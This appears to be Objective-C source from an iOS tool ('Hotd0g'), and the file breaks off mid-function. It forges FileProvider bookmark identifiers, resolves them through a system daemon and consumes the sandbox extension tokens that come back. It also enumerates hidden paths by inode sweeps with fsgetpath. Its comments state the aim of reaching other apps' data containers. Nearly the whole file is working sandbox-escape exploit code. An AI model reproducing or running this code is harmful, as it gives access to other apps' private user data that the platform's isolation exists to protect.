    NSString *detail = winner[@"detail"] ?: [[attempts valueForKey:@"detail"] componentsJoinedByString:@"; "];
    L(@"respring result=%@ method=%@", winner ? @"ok" : @"no-method", method);
    return @{ @"ok": @(winner != nil), @"method": method, @"detail": detail ?: @"",
              @"attempts": attempts };
}

int hd_release_grant(int64_t handle) {
    if (handle < 0) return 0;
    errno = 0;
    int status = sandbox_extension_release(handle);
    if (status != 0) L(@"grant stage=release result=error status=%d errno=%d", status, errno);
    return status;
}

NSDictionary *hd_identity(void) {
    struct utsname u;
    uname(&u);
    NSOperatingSystemVersion v = [NSProcessInfo processInfo].operatingSystemVersion;
    NSString *build = @"";
    size_t len = 0;
    if (sysctlbyname("kern.osversion", NULL, &len, NULL, 0) == 0 && len) {
        char *b = malloc(len);
        if (b && sysctlbyname("kern.osversion", b, &len, NULL, 0) == 0) build = @(b);
        free(b);
    }
    return @{
        @"machine": @(u.machine),
        @"os": [NSString stringWithFormat:@"%ld.%ld.%ld", (long)v.majorVersion,
                (long)v.minorVersion, (long)v.patchVersion],
        @"build": build,
        @"bundleID": [NSBundle mainBundle].bundleIdentifier ?: @"",
        @"pid": @(getpid()),
        @"uid": @(getuid()),
    };
}

#pragma mark - synchronous bookmark resolution


/// One synchronous resolveBookmarkData: round trip against the live proxy.
static BOOL ResolveOnceTimeoutOnProxy(id proxy, NSData *bm, NSString **outURL, NSData **outScope,
                                       NSString **outErr, NSTimeInterval timeout) {
    if (!proxy) { if (outErr) *outErr = @"no proxy"; return NO; }
    __block NSString *url = nil, *err = nil;
    __block NSData *scope = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [proxy resolveBookmarkData:bm completion:^(FPSandboxingURLWrapper *w, NSData *b, NSError *e) {
        id wo = (id)w;
        if (wo) {
            @try {
                scope = [wo valueForKey:@"scope"];
                url = [[wo valueForKey:@"url"] path];
            } @catch (NSException *ex) { err = ex.reason; }
        }
        if (e) err = [NSString stringWithFormat:@"%@ %ld %@", e.domain, (long)e.code,
                      e.localizedDescription ?: @""];
        dispatch_semaphore_signal(sem);
    }];
    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW,
            (int64_t)(timeout * NSEC_PER_SEC))) != 0) {
        if (outErr) *outErr = [NSString stringWithFormat:@"no reply within %.2fs", timeout];
        return NO;
    }
    if (outURL) *outURL = url;
    if (outScope) *outScope = scope;
    if (outErr) *outErr = err;
    return scope.length > 0;
}

static BOOL ResolveOnceTimeout(NSData *bm, NSString **outURL, NSData **outScope,
                               NSString **outErr, NSTimeInterval timeout) {
    return ResolveOnceTimeoutOnProxy(gProxy, bm, outURL, outScope, outErr, timeout);
}

static int64_t ConsumeScope(NSData *scope) {
    if (!scope.length) return -1;
    NSMutableData *z = [scope mutableCopy];
    char nul = 0; [z appendBytes:&nul length:1];
    return sandbox_extension_consume((const char *)z.bytes);
}

static NSData *BookmarkFor(NSString *path, NSString **outErr) {
    NSError *e = nil;
    NSData *bm = [[NSURL fileURLWithPath:path] bookmarkDataWithOptions:0
                                       includingResourceValuesForKeys:nil
                                                        relativeToURL:nil error:&e];
    if (!bm.length && outErr)
        *outErr = [NSString stringWithFormat:@"%@ %ld", e.domain, (long)e.code];
    return bm;
}

#pragma mark - bookmark blob structure

static uint32_t BMRead32(NSData *d, NSUInteger off, BOOL *ok) {
    if (off + 4 > d.length) { *ok = NO; return 0; }
    uint32_t v = 0;
    [d getBytes:&v range:NSMakeRange(off, 4)];
    return OSSwapLittleToHostInt32(v);
}

#pragma mark - bookmark record lookup

/// Record offset for a TOC key, or UINT32_MAX. Walks the whole TOC chain.
static uint32_t BMKeyOffset(NSData *bm, NSUInteger hdr, uint32_t key) {
    BOOL ok = YES;
    uint32_t tocOff = BMRead32(bm, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t next  = BMRead32(bm, t + 12, &ok);
        uint32_t count = BMRead32(bm, t + 16, &ok);
        if (!ok || count > 256) break;
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = BMRead32(bm, e, &ok);
            uint32_t o = BMRead32(bm, e + 4, &ok);
            if (!ok) break;
            if (k == key) return o;
        }
        tocOff = next;
    }
    return UINT32_MAX;
}

#pragma mark - bookmark serializer

/// Re-serializes a bookmark, preserving its header and TOC chain. Array records (0x0601)
/// hold child offsets, so children are emitted first and the offsets rewritten.
static uint32_t BMEmit(NSData *src, NSUInteger hdr, uint32_t oldOff,
                       NSMutableData *body, NSMutableDictionary *memo,
                       uint32_t leafOldOff, NSData *leafReplacement,
                       uint32_t leafType, BOOL *bad);

/// Appends one record and returns its new offset (relative to hdr).
static uint32_t BMAppend(NSMutableData *body, uint32_t type, const void *data, uint32_t len) {
    while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
    uint32_t off = (uint32_t)body.length;
    uint32_t l = OSSwapHostToLittleInt32(len), t = OSSwapHostToLittleInt32(type);
    [body appendBytes:&l length:4];
    [body appendBytes:&t length:4];
    if (len) [body appendBytes:data length:len];
    while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
    return off;
}

static uint32_t BMEmit(NSData *src, NSUInteger hdr, uint32_t oldOff,
                       NSMutableData *body, NSMutableDictionary *memo,
                       uint32_t leafOldOff, NSData *leafReplacement,
                       uint32_t leafType, BOOL *bad) {
    if (*bad) return 0;
    // The leaf is emitted fresh, at its new length, and must not be memoised
    // against the old offset in case the same string record is shared.
    if (oldOff == leafOldOff && leafReplacement) {
        return BMAppend(body, leafType, leafReplacement.bytes, (uint32_t)leafReplacement.length);
    }
    NSNumber *seen = memo[@(oldOff)];
    if (seen) return seen.unsignedIntValue;

    BOOL ok = YES;
    NSUInteger base = hdr + oldOff;
    uint32_t len  = BMRead32(src, base, &ok);
    uint32_t type = BMRead32(src, base + 4, &ok);
    if (!ok || base + 8 + len > src.length) { *bad = YES; return 0; }

    uint32_t newOff;
    if (type == 0x0601) {
        NSMutableArray *children = [NSMutableArray array];
        for (uint32_t i = 0; i + 4 <= len; i += 4) {
            uint32_t c = BMRead32(src, base + 8 + i, &ok);
            if (!ok) { *bad = YES; return 0; }
            [children addObject:@(BMEmit(src, hdr, c, body, memo, leafOldOff, leafReplacement,
                                        leafType, bad))];
            if (*bad) return 0;
        }
        NSMutableData *offs = [NSMutableData data];
        for (NSNumber *n in children) {
            uint32_t v = OSSwapHostToLittleInt32(n.unsignedIntValue);
            [offs appendBytes:&v length:4];
        }
        newOff = BMAppend(body, 0x0601, offs.bytes, (uint32_t)offs.length);
    } else {
        newOff = BMAppend(body, type, (const uint8_t *)src.bytes + base + 8, len);
    }
    memo[@(oldOff)] = @(newOff);
    return newOff;
}

#pragma mark - the FileProvider item identifier (bookmark key 0x2070)

/// Raw bytes of the record a TOC key points at, with its type. Nil when the key is absent.
static NSData *BMRecordFor(NSData *bm, uint32_t key, uint32_t *outType) {
    BOOL ok = YES;
    uint32_t hdr = BMRead32(bm, 12, &ok);
    if (!ok) return nil;
    uint32_t off = BMKeyOffset(bm, hdr, key);
    if (off == UINT32_MAX) return nil;
    NSUInteger base = hdr + off;
    uint32_t len  = BMRead32(bm, base, &ok);
    uint32_t type = BMRead32(bm, base + 4, &ok);
    if (!ok || base + 8 + len > bm.length) return nil;
    if (outType) *outType = type;
    return [bm subdataWithRange:NSMakeRange(base + 8, len)];
}

/// Full rebuild replacing ONE TOC key's record wholesale (any length/type), or dropping it.

static NSData *RebuildWithKey(NSData *src, uint32_t key, NSData *newRec,
                              uint32_t newType, BOOL drop, NSString **err) {
    BOOL ok = YES;
    uint32_t hdr = BMRead32(src, 12, &ok);
    if (!ok || hdr < 16 || hdr > src.length) { if (err) *err = @"bad header"; return nil; }
    uint32_t targetOff = BMKeyOffset(src, hdr, key);
    if (targetOff == UINT32_MAX && drop) {
        if (err) *err = [NSString stringWithFormat:@"key 0x%04x absent", key];
        return nil;
    }

    NSMutableArray *tocIDs = [NSMutableArray array], *tocEntries = [NSMutableArray array];
    uint32_t tocOff = BMRead32(src, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t tid = BMRead32(src, t + 8, &ok), next = BMRead32(src, t + 12, &ok);
        uint32_t count = BMRead32(src, t + 16, &ok);
        if (!ok || count > 256) { if (err) *err = @"bad TOC"; return nil; }
        NSMutableArray *ents = [NSMutableArray array];
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = BMRead32(src, e, &ok), o = BMRead32(src, e + 4, &ok);
            if (!ok) { if (err) *err = @"bad TOC entry"; return nil; }
            if (drop && k == key) continue;
            [ents addObject:@[@(k), @(o)]];
        }
        [tocIDs addObject:@(tid)];
        [tocEntries addObject:ents];
        tocOff = next;
    }
    if (!tocIDs.count) { if (err) *err = @"no TOC"; return nil; }
    if (targetOff == UINT32_MAX && newRec) {
        NSMutableArray *primary = tocEntries[0];
        if (primary.count >= 256) { if (err) *err = @"primary TOC full"; return nil; }
        [primary addObject:@[@(key), @(UINT32_MAX)]];
    }

    NSMutableData *body = [NSMutableData data];
    uint32_t zero = 0;
    [body appendBytes:&zero length:4];
    NSMutableDictionary *memo = [NSMutableDictionary dictionary];
    BOOL bad = NO;
    NSMutableArray *newEntries = [NSMutableArray array];
    for (NSArray *ents in tocEntries) {
        NSMutableArray *ne = [NSMutableArray array];
        for (NSArray *kv in ents) {
            uint32_t k = [kv[0] unsignedIntValue], o = [kv[1] unsignedIntValue];
            uint32_t n = BMEmit(src, hdr, o, body, memo,
                                newRec ? targetOff : UINT32_MAX, newRec, newType, &bad);
            if (bad) { if (err) *err = @"record walk failed"; return nil; }
            [ne addObject:@[@(k), @(n)]];
        }
        [newEntries addObject:ne];
    }

    NSMutableArray *tocOffsets = [NSMutableArray array];
    for (NSUInteger i = 0; i < newEntries.count; i++) {
        while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
        [tocOffsets addObject:@(body.length)];
        NSArray *ne = newEntries[i];
        uint32_t count = (uint32_t)ne.count, size = 20 + count * 12 - 8;
        uint32_t magic = 0xfffffffe, tid = [tocIDs[i] unsignedIntValue], next = 0, v;
        v = OSSwapHostToLittleInt32(size);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(magic); [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(tid);   [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(next);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(count); [body appendBytes:&v length:4];
        for (NSArray *kv in ne) {
            v = OSSwapHostToLittleInt32([kv[0] unsignedIntValue]); [body appendBytes:&v length:4];
            v = OSSwapHostToLittleInt32([kv[1] unsignedIntValue]); [body appendBytes:&v length:4];
            v = 0; [body appendBytes:&v length:4];
        }
    }
    for (NSUInteger i = 0; i + 1 < tocOffsets.count; i++) {
        uint32_t nextOff = OSSwapHostToLittleInt32([tocOffsets[i + 1] unsignedIntValue]);
        [body replaceBytesInRange:NSMakeRange([tocOffsets[i] unsignedIntValue] + 12, 4)
                        withBytes:&nextOff length:4];
    }
    uint32_t firstTOC = OSSwapHostToLittleInt32([tocOffsets[0] unsignedIntValue]);
    [body replaceBytesInRange:NSMakeRange(0, 4) withBytes:&firstTOC length:4];

    NSMutableData *outBM = [NSMutableData dataWithBytes:src.bytes length:hdr];
    [outBM appendData:body];
    uint32_t total = OSSwapHostToLittleInt32((uint32_t)outBM.length);
    [outBM replaceBytesInRange:NSMakeRange(4, 4) withBytes:&total length:4];
    return outBM;
}

/// Resolve and report which URL came back - the whole point of the swap tests is WHICH
/// path the daemon hands back, not merely whether it succeeded.


/// Swap one `fp:` identifier's item component, keeping everything else - including the
/// 32-byte base64 prefix - byte for byte.


static NSString *FPIDMake(NSString *blob, NSString *provider, NSString *domain, NSString *item) {
    return [NSString stringWithFormat:@"fp:/%@/%@/%@/%@", blob, provider, domain, item];
}

#pragma mark - fsgetpath

#include <sys/syscall.h>
#include <sys/mount.h>

#ifndef SYS_fsgetpath
#define SYS_fsgetpath 557
#endif

/// fsgetpath(buf, buflen, fsid*, objid) -> length, or -1/errno.
static long FsGetPath(char *buf, size_t len, fsid_t fsid, uint64_t objid) {
    return syscall(SYS_fsgetpath, buf, len, &fsid, objid);
}

#pragma mark - inode sweep as a capability

static NSArray<NSDictionary *> *gSweep = nil;

static NSLock *SweepLock(void) {
    static NSLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = [NSLock new]; });
    return lock;
}

static NSArray<NSDictionary *> *SweepSnapshot(void) {
    NSLock *lock = SweepLock();
    [lock lock];
    NSArray<NSDictionary *> *snapshot = gSweep;
    [lock unlock];
    return snapshot;
}

NSDictionary *hd_inode_sweep(unsigned long long maxInodes, double seconds) {
    struct statfs sfs;
    if (statfs("/private/var/mobile", &sfs) != 0)
        return @{ @"tried": @0, @"resolved": @0, @"hidden": @0, @"elapsed": @0,
                  @"categories": @[], @"paths": @[] };
    fsid_t fsid = sfs.f_fsid;
    NSString *ourContainer = [[[NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES) firstObject]
        stringByDeletingLastPathComponent] copy];

    NSMutableArray<NSDictionary *> *paths = [NSMutableArray array];
    NSDate *t0 = [NSDate date];
    unsigned long long tried = 0, resolved = 0, hidden = 0;
    char buf[PATH_MAX];

    // name -> @[total, hidden, NSMutableArray samples]
    NSMutableDictionary *cats = [NSMutableDictionary dictionary];
    void (^bump)(NSString *, BOOL, NSString *) = ^(NSString *cat, BOOL isHidden, NSString *p) {
        NSMutableArray *c = cats[cat];
        if (!c) { c = [NSMutableArray arrayWithObjects:@0, @0, [NSMutableArray array], nil]; cats[cat] = c; }
        c[0] = @([c[0] unsignedLongLongValue] + 1);
        if (isHidden) {
            c[1] = @([c[1] unsignedLongLongValue] + 1);
            NSMutableArray *samples = c[2];
            if (samples.count < 8) [samples addObject:p];
        }
    };

    for (unsigned long long ino = 1; ino <= maxInodes; ino++) {
        if (-[t0 timeIntervalSinceNow] > seconds) break;
        tried++;
        if (FsGetPath(buf, sizeof(buf), fsid, ino) < 0) continue;
        resolved++;
        NSString *p = @(buf);
        if (!p) continue;
        struct stat st;
        BOOL accessible = (lstat(p.fileSystemRepresentation, &st) == 0);
        if (!accessible) hidden++;

        NSString *cat;
        if (ourContainer.length && [p hasPrefix:ourContainer]) {
            cat = @"our own container";
        } else if ([p hasPrefix:@"/private/var/mobile/Containers/Data/Application/"]) {
            cat = @"other apps' data containers";
        } else if ([p hasPrefix:@"/private/var/mobile/Containers/Shared/AppGroup/"]) {
            cat = @"app groups";
        } else if ([p hasPrefix:@"/private/var/mobile/Containers/Data/PluginKitPlugin/"]) {
            cat = @"app extensions";
        } else if ([p hasPrefix:@"/private/var/mobile/Library/"]) {
            cat = @"user Library";
        } else if ([p hasPrefix:@"/private/var/mobile/Media/"]) {
            cat = @"user Media";
        } else {
            cat = @"other";
        }
        bump(cat, !accessible, p);

        [paths addObject:@{ @"ino": @(ino), @"path": p, @"accessible": @(accessible) }];
    }

    NSMutableArray *catsOut = [NSMutableArray array];
    for (NSString *k in [cats.allKeys sortedArrayUsingComparator:^NSComparisonResult(NSString *a, NSString *b) {
        return [cats[b][0] compare:cats[a][0]];
    }]) {
        NSArray *c = cats[k];
        [catsOut addObject:@{ @"name": k, @"total": c[0], @"hidden": c[1], @"samples": c[2] }];
    }

    double el = -[t0 timeIntervalSinceNow];
    L(@"inode sweep: %llu tried, %llu resolved, %llu hidden, %.2fs", tried, resolved, hidden, el);
    for (NSDictionary *c in catsOut)
        L(@"   %-32s total %@  hidden %@", [c[@"name"] UTF8String], c[@"total"], c[@"hidden"]);

    NSArray<NSDictionary *> *completed = [paths copy];
    NSLock *lock = SweepLock();
    [lock lock];
    gSweep = completed;
    [lock unlock];

    return @{ @"tried": @(tried), @"resolved": @(resolved), @"hidden": @(hidden),
              @"elapsed": @(el), @"categories": catsOut, @"paths": completed };
}

/// A carrier bookmark plus the two identifier components we must reuse verbatim: the
/// prefix (ignored by the daemon but structurally required) and a REAL domain UUID.
static NSString *gCarrierSource = nil;
static BOOL gCarrierReady = NO;
static BOOL gCarrierResetPending = NO;

static BOOL FPCarrier(NSData **outBM, NSString **outBlob, NSString **outDomain) {
    static NSData *bm; static NSString *blob, *dom;
    static NSLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = [NSLock new]; });
    [lock lock];

    if (gCarrierResetPending) {
        bm = nil; blob = nil; dom = nil;
        gCarrierResetPending = NO;
        gCarrierReady = NO;
    }

    if (bm) {
        if (outBM) *outBM = bm;
        if (outBlob) *outBlob = blob;
        if (outDomain) *outDomain = dom;
        [lock unlock];
        return YES;
    }

    // Only successful discovery is cached. A cold daemon or an unavailable CloudDocs
    // directory must not disable every provider route until the process is restarted.
    // Sources are tried in order: own Documents/mounted (visible in Files as
    // "On iPhone / Nime") -> saved bookmark -> Mobile Documents/com~apple~CloudDocs ->
    // AppGroup File Provider Storage -> root Mobile Documents. The first bookmark that
    // carries a FileProvider identifier (key 0x2070) is used. Bookmarks without fpid
    // are rejected and the next source is tried.
    NSDictionary *carrierGrant = nil;
    @try {
        NSMutableArray *candidates = [NSMutableArray array];
        NSFileManager *fm = [NSFileManager defaultManager];
        NSArray *docDirs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
        if (docDirs.count) {
            NSString *mounted = [docDirs[0] stringByAppendingPathComponent:@"mounted"];
            [fm createDirectoryAtPath:mounted withIntermediateDirectories:YES attributes:nil error:nil];
            // Own-documents carriers are scoped to this app's container and do NOT
            // grant access to other apps' containers on iOS 27.3. Try them only as
            // a last resort, after every volume-wide source below.
        }
        NSData *savedBM = [[NSUserDefaults standardUserDefaults] dataForKey:@"Hotd0gCarrierBookmark.v1"];
        if (savedBM.length) {
            [candidates addObject:@{ @"source": @"saved-bookmark", @"bookmark": savedBM }];
        }
        NSArray *mobileDocs = [fm contentsOfDirectoryAtPath:@"/private/var/mobile/Library/Mobile Documents" error:nil];
        for (NSString *child in [mobileDocs sortedArrayUsingSelector:@selector(compare:)]) {
            if ([child hasPrefix:@"."]) continue;
            [candidates addObject:@{ @"source": @"mobile-documents-child", @"path": [@"/private/var/mobile/Library/Mobile Documents" stringByAppendingPathComponent:child] }];
        }
        [candidates addObject:@{ @"source": @"mobile-documents-cloud", @"path": @"/private/var/mobile/Library/Mobile Documents/com~apple~CloudDocs" }];
        NSString *appGroupPath = nil;
        NSArray *groups = [fm contentsOfDirectoryAtPath:@"/private/var/mobile/Containers/Shared/AppGroup" error:nil];
        for (NSString *name in groups) {
            NSString *storage = [@"/private/var/mobile/Containers/Shared/AppGroup" stringByAppendingPathComponent:[name stringByAppendingPathComponent:@"File Provider Storage"]];
            if ([fm fileExistsAtPath:storage]) { appGroupPath = storage; break; }
        }
        if (appGroupPath) {
            [candidates addObject:@{ @"source": @"appgroup-fileprovider", @"path": appGroupPath }];
        }
        [candidates addObject:@{ @"source": @"mobile-documents-root", @"path": @"/private/var/mobile/Library/Mobile Documents" }];

        // Own-documents carriers are scoped to this app's container and do not
        // grant access to other apps' containers on iOS 27.3. Tried only as a
        // last resort, after every volume-wide source above.
        if (docDirs.count) {
            [candidates addObject:@{ @"source": @"own-documents-root", @"path": docDirs[0] }];
            NSString *mounted = [docDirs[0] stringByAppendingPathComponent:@"mounted"];
            [fm createDirectoryAtPath:mounted withIntermediateDirectories:YES attributes:nil error:nil];
            [candidates addObject:@{ @"source": @"own-documents-mounted", @"path": mounted }];
        }

        // Best carrier found so far. Prefer a volume-wide (non-own-documents) carrier
        // over an own-documents one: own-documents carriers are scoped to this app's
        // container and cannot grant access to other apps' containers on iOS 27.3.
        NSData *bestBM = nil; NSString *bestBlob = nil; NSString *bestSource = nil;
        BOOL bestIsOwn = NO;
        for (NSDictionary *cand in candidates) {
            NSString *source = cand[@"source"];
            BOOL isOwn = [source hasPrefix:@"own-documents"];
            NSData *b = nil;
            NSString *e = nil;
            if (cand[@"bookmark"]) {
                b = cand[@"bookmark"];
            } else {
                NSString *path = cand[@"path"];
                if (![source hasPrefix:@"own-documents"]) {
                    carrierGrant = hd_grant(path);
                }
                b = BookmarkFor(path, &e);
            }
            if (!b.length) {
                L(@"carrier source=%@ fpid=no bytes=0 result=skip reason=no-bookmark detail=%@", source, e.length ? e : @"empty");
            } else {
                NSData *rec = BMRecordFor(b, 0x2070, NULL);
                NSString *fpid = rec ? [[NSString alloc] initWithData:rec encoding:NSUTF8StringEncoding] : nil;
                // WQFiles: the blob is base64 and may contain "/", so split at
                // the provider ("/com."), never on the second "/". Naive
                // splitting truncated the blob and broke every forged fpid.
                NSString *rawBlob = nil;
                if ([fpid hasPrefix:@"fp:/"] && fpid.length > 4) {
                    NSRange provRange = [fpid rangeOfString:@"/com." options:0 range:NSMakeRange(4, fpid.length - 4)];
                    if (provRange.location != NSNotFound && provRange.location > 4) {
                        rawBlob = [fpid substringWithRange:NSMakeRange(4, provRange.location - 4)];
                    }
                }
                if (!rawBlob.length && [fpid hasPrefix:@"fp:/"]) {
                    NSArray *p = [fpid componentsSeparatedByString:@"/"];
                    if (p.count >= 2 && [p[1] length]) rawBlob = p[1];
                }
                if (!fpid.length) {
                    L(@"carrier source=%@ fpid=no bytes=%lu result=skip reason=no-fpid", source, (unsigned long)b.length);
                } else if (rawBlob.length) {
                    L(@"carrier source=%@ fpid=yes bytes=%lu blob=%lu domain=empty result=ok", source, (unsigned long)b.length, (unsigned long)rawBlob.length);
                    L(@"carrier fpid=%@", fpid);
                    if (bestBM == nil || (!isOwn && bestIsOwn)) {
                        bestBM = b; bestBlob = rawBlob; bestSource = source; bestIsOwn = isOwn;
                    }
                } else {
                    L(@"carrier source=%@ fpid=no bytes=%lu result=skip reason=no-fpid fpid=%@", source, (unsigned long)b.length, fpid);
                }
            }
            NSNumber *handle = carrierGrant[@"handle"];
            if (handle) { hd_release_grant(handle.longLongValue); carrierGrant = nil; }
        }
        if (bestBM) {
            bm = bestBM; blob = bestBlob; dom = @"";
            gCarrierSource = bestSource;
            gCarrierReady = YES;
            // Persist only volume-wide carriers; an own-documents carrier is
            // scoped and must not become the cached default for future runs.
            if (!bestIsOwn) {
                [[NSUserDefaults standardUserDefaults] setObject:bm forKey:@"Hotd0gCarrierBookmark.v1"];
            }
            L(@"carrier stage=resolved result=ok source=%@ own=%d", bestSource ?: @"?", bestIsOwn);
        } else {
            L(@"carrier stage=bookmark result=error detail=no source with fpid");
        }
    } @catch (NSException *ex) {
        L(@"carrier stage=exception result=error name=%@ reason=%@", ex.name, ex.reason ?: @"");
    } @finally {
        // The carrier grant is needed only while its source bookmark is created.
        // It is unrelated to the later target grant and must not remain leaked.
        NSNumber *handle = carrierGrant[@"handle"];
        if (handle) hd_release_grant(handle.longLongValue);
        [lock unlock];
    }

    if (!bm) return NO;
    if (outBM) *outBM = bm;
    if (outBlob) *outBlob = blob;
    if (outDomain) *outDomain = dom;
    return YES;
}


NSDictionary *hd_carrier_status(void) {
    if (gCarrierReady) {
        return @{ @"source": gCarrierSource ?: @"", @"fpid": @YES };
    }
    return @{ @"source": gCarrierSource ?: @"none", @"fpid": @NO };
}

NSDictionary *hd_prepare_carrier(void) {
    NSData *bm = nil; NSString *blob = nil, *dom = nil;
    (void)FPCarrier(&bm, &blob, &dom);
    return hd_carrier_status();
}

NSDictionary *hd_clear_carrier(void) {
    gCarrierResetPending = YES;
    gCarrierReady = NO;
    gCarrierSource = nil;
    [[NSUserDefaults standardUserDefaults] removeObjectForKey:@"Hotd0gCarrierBookmark.v1"];
    L(@"carrier cleared: cached bookmark removed, re-discovery forced");
    return @{ @"ok": @YES, @"source": @"none", @"fpid": @NO };
}

NSDictionary *hd_set_carrier_bookmark(NSData *bookmark) {
    if (!bookmark.length)
        return @{ @"ok": @NO, @"error": @"empty bookmark data" };
    NSData *rec = BMRecordFor(bookmark, 0x2070, NULL);
    NSString *fpid = rec ? [[NSString alloc] initWithData:rec encoding:NSUTF8StringEncoding] : nil;
    NSString *rawBlob = nil;
    if ([fpid hasPrefix:@"fp:/"] && fpid.length > 4) {
        NSRange provRange = [fpid rangeOfString:@"/com." options:0 range:NSMakeRange(4, fpid.length - 4)];
        if (provRange.location != NSNotFound && provRange.location > 4)
            rawBlob = [fpid substringWithRange:NSMakeRange(4, provRange.location - 4)];
    }
    if (!rawBlob.length)
        return @{ @"ok": @NO, @"error": @"bookmark has no FileProvider identifier (key 0x2070); pick a folder shared via Files (On My iPhone)" };
    [[NSUserDefaults standardUserDefaults] setObject:bookmark forKey:@"Hotd0gCarrierBookmark.v1"];
    gCarrierResetPending = YES;
    gCarrierReady = NO;
    gCarrierSource = nil;
    NSData *bm = nil; NSString *blob = nil, *dom = nil;
    BOOL ok = FPCarrier(&bm, &blob, &dom);
    L(@"carrier setup: ok=%d source=%@ blob=%lu", ok, gCarrierSource ?: @"none", (unsigned long)(blob.length));
    return @{ @"ok": @(ok), @"source": gCarrierSource ?: @"none", @"fpid": @YES,
              @"blob": blob ?: @"", @"error": ok ? @"" : @"discovery failed" };
}

static NSDictionary *ProbeProviderDomainTimeout(NSString *prov, NSString *domOverride,
                                                NSString *item, NSTimeInterval timeout) {
    NSData *bm; NSString *blob, *dom;
    if (!FPCarrier(&bm, &blob, &dom))
        return @{ @"provider": prov, @"state": @"error", @"error": @"no carrier bookmark" };
    // nil means "reuse the carrier domain"; an empty string is a real empty
    // domain and must serialize as `provider//item`. The old length check made
    // every intended empty-domain probe silently reuse CloudDocs' UUID.
    if (domOverride != nil) dom = domOverride;
    NSString *fpid = [NSString stringWithFormat:@"fp:/%@/%@/%@/%@", blob, prov, dom, item];
    NSString *er = nil;
    NSData *forged = RebuildWithKey(bm, 0x2070, [fpid dataUsingEncoding:NSUTF8StringEncoding],
                                    0x0101, NO, &er);
    if (!forged)
        return @{ @"provider": prov, @"state": @"error", @"error": er ?: @"rebuild failed" };
    NSString *u = nil, *err = nil; NSData *sc = nil;
    if (!ResolveOnceTimeout(forged, &u, &sc, &err, timeout)) {
        // -2001 no such provider; -2014 invalid provider; -1005 answered without item.
        // Timeouts and unrelated errors are not evidence that a provider is absent.
        BOOL registered = [err containsString:@"-1005"];
        BOOL absent = [err containsString:@"-2001"] || [err containsString:@"-2014"];
        NSString *state = registered ? @"registered" : absent ? @"absent" : @"error";
        return @{ @"provider": prov, @"state": state, @"error": err ?: @"?" };
    }
    int64_t handle = ConsumeScope(sc);
    NSString *real = NormalizedPrivatePath(u);
    long entries = -1;
    errno = 0;
    DIR *d = opendir(real.fileSystemRepresentation);
    int listError = d ? 0 : errno;
    int readError = 0;
    if (d) {
        entries = 0;
        struct dirent *e;
        for (;;) {
            errno = 0;
            e = readdir(d);
            if (!e) { readError = errno; break; }
            if (!strcmp(e->d_name, ".") || !strcmp(e->d_name, "..")) continue;
            entries++;
        }
        closedir(d);
    }
    if (handle < 0) {
        return @{ @"provider": prov, @"state": @"error", @"path": real,
                  @"error": [NSString stringWithFormat:@"sandbox_extension_consume failed: %lld", handle],
                  @"tokenClass": TokenClass(sc), @"tokenBytes": @(sc.length), @"item": item };
    }
    // Keep the process-scoped grant alive for the caller. Release only after the
    // actual file operation; releasing here made a successful probe unusable.
    return @{ @"provider": prov, @"state": @"granted", @"path": real, @"url": u ?: @"",
              @"tokenClass": TokenClass(sc), @"tokenBytes": @(sc.length),
              @"writable": @(access(real.fileSystemRepresentation, W_OK) == 0),
              @"entries": @(entries), @"listErrno": @(listError),
              @"readErrno": @(readError), @"item": item, @"handle": @(handle) };
}

static NSDictionary *ProbeProviderDomain(NSString *prov, NSString *domOverride, NSString *item) {
    return ProbeProviderDomainTimeout(prov, domOverride, item, 8);
}

#pragma mark - granting by inode, and the whole-volume browser

/// path -> inode, built from the sweep. fsgetpath names paths the sandbox hides, so this
/// map covers targets we cannot `stat` and therefore cannot bookmark by path at all.
static NSDictionary<NSString *, NSNumber *> *gInoOf = nil;

static NSDictionary<NSString *, NSNumber *> *BuildInoMap(void) {
    // Built exactly once from one completed sweep snapshot. dispatch_once blocks the
    // second caller until the immutable map is fully published.
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        NSArray<NSDictionary *> *paths = SweepSnapshot();
        if (!paths.count) paths = hd_inode_sweep(1200000, 10)[@"paths"];
        NSMutableDictionary *m = [NSMutableDictionary dictionary];
        for (NSDictionary *en in paths) {
            NSString *p = en[@"path"];
            if (!p) continue;
            m[p] = en[@"ino"];
            // fsgetpath reports /private/var/...; callers often hold the /var/... spelling.
            if ([p hasPrefix:@"/private"]) m[[p substringFromIndex:8]] = en[@"ino"];
            else m[[@"/private" stringByAppendingString:p]] = en[@"ino"];
        }
        gInoOf = [m copy];
        L(@"inode map: %lu paths", (unsigned long)gInoOf.count);
    });
    return gInoOf;
}

/// Grant a path through the LocalStorage provider's `fid=<inode>` item namespace rather
/// than through a path bookmark. Works on paths that cannot be stat'd, which is the whole
/// point: those cannot be bookmarked by path at all.
static unsigned long long ResolveInodeByWalk(NSString *path, NSString **outStage, NSString **outDetail);

static unsigned long long WalkFailure(NSString **outStage, NSString **outDetail,
                                      NSString *stage, NSString *detail) {
    if (outStage) *outStage = stage;
    if (outDetail) *outDetail = detail;
    L(@"LocalStorage/fid walk stage=%@ result=error detail=%@", stage, detail);
    return 0;
}

NSDictionary *hd_fid_grant(NSString *path) {
    if (!gProxy) {
        NSDictionary *connection = hd_connect();
        // A control-timeout still leaves a proxy which may resolve bookmarks. Only
        // the absence of that proxy makes provider work impossible up front.
        if (!gProxy)
